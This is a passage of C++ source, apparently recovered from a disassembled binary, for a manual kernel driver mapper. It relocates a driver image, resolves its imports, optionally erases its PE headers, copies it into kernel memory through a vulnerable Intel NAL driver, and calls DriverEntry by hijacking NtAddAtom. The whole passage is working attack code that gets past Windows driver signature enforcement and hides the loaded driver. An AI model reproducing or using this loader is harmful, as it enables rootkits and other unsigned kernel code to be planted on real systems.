            if (blk->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) ||
                blk->SizeOfBlock > end - cursor) {
                return cleanup_fail("Invalid relocation block in PE image");
            }
            const uint32_t cnt = (blk->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(uint16_t);
            const auto* ent = reinterpret_cast<const uint16_t*>(
                local_img + cursor + sizeof(IMAGE_BASE_RELOCATION));
            for (uint32_t i = 0; i < cnt; ++i) {
                if ((ent[i] >> 12) == IMAGE_REL_BASED_DIR64) {
                    const uint64_t target = static_cast<uint64_t>(blk->VirtualAddress) +
                                            (ent[i] & 0xFFFu);
                    if (target > img_size || sizeof(int64_t) > img_size - target) {
                        return cleanup_fail("Invalid relocation target in PE image");
                    }
                    *reinterpret_cast<int64_t*>(local_img + target) += reloc_delta;
                }
            }
            cursor += blk->SizeOfBlock;
        }
    }

    // @0x140014bfa..0x140014d4a
    if (!fix_mapped_security_cookie(local_img, img_size, k_pool)) { // original: sub_140014300
        return cleanup_fail("Failed to fix cookie");
    }
    if (!resolve_mapped_driver_imports(local_img, img_size)) { // original: sub_140014550
        return cleanup_fail("Failed to resolve imports");
    }

    const uint64_t entry_rva = nt->OptionalHeader.AddressOfEntryPoint;
    if (destroy_header) {
        std::memset(local_img, 0, hdr_size);
    }

    // @0x140014eaf: Copy mapped driver image to kernel pool (exact allocation size).
    if (!intel_nal_copy_memory(reinterpret_cast<void*>(k_pool), local_img, img_size)) { // original: sub_14000cad0
        return cleanup_fail("Failed to write local image to remote image");
    }

    // @0x1400151f2: Call DriverEntry (`k_pool + AddressOfEntryPoint`) via NtAddAtom hijack (`sub_140015690`)
    const uint64_t entry_va = k_pool + entry_rva;
    NTSTATUS drv_status = 0;
    if (!call_kernel_function_via_nt_add_atom(&drv_status, entry_va, static_cast<uint64_t>(0), static_cast<uint64_t>(0))) { // original: sub_140013800
        return cleanup_fail("Callback returns false, failed!");
    }

    if (out_status) *out_status = static_cast<uint32_t>(drv_status); // @0x140015355
    if (drv_status != 0) {
        char err_txt[64];
        std::snprintf(err_txt, sizeof(err_txt), "DriverEntry failed! Status: 0x%08X", static_cast<unsigned>(drv_status)); // @0x1400154af
        return cleanup_fail(err_txt); // @0x14001551c
    }

    if (free_mode) {
        if (!kernel_ex_free_pool(k_pool)) { // original: sub_14000d330
            MessageBoxA(nullptr, "WARNING: Failed to free memory!", "Driver", MB_ICONERROR);
        }
    }
    VirtualFree(local_img, 0, MEM_RELEASE);    // @0x140015660
    return k_pool;
}
